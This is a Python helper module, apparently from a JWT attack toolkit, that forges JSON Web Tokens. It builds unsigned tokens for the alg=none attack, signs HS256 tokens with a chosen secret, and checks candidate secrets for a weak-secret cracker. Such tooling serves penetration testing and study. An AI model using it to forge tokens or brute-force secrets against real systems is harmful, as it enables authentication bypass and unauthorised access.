"""
encoder.py — builds (forges) JWTs from scratch. Every attack module uses
this instead of reimplementing base64url+JSON encoding itself.
"""

import base64
import json
import hmac
import hashlib


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


# kept as an alias for any older internal references
_b64url_encode = b64url_encode


def encode_unsigned(header: dict, payload: dict) -> str:
    """Builds a token with NO signature segment at all (for the alg=none attack)."""
    header_b64 = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{header_b64}.{payload_b64}."


def encode_hs256(header: dict, payload: dict, secret: str) -> str:
    """Builds a properly HS256-signed token with the given secret."""
    header = dict(header, alg="HS256")
    header_b64 = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode()
    signature = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{header_b64}.{payload_b64}.{_b64url_encode(signature)}"


def verify_hs256(token: str, secret: str) -> bool:
    """Checks whether `secret` is the correct HS256 signing key for `token`,
    without relying on any JWT library — this is the primitive the weak-secret
    cracker is built on."""
    try:
        header_b64, payload_b64, signature_b64 = token.split(".")
    except ValueError:
        return False

    signing_input = f"{header_b64}.{payload_b64}".encode()
    expected_sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    expected_b64 = base64.urlsafe_b64encode(expected_sig).rstrip(b"=").decode()
    # constant-time compare, same reason real signature checks use it
    return hmac.compare_digest(expected_b64, signature_b64)
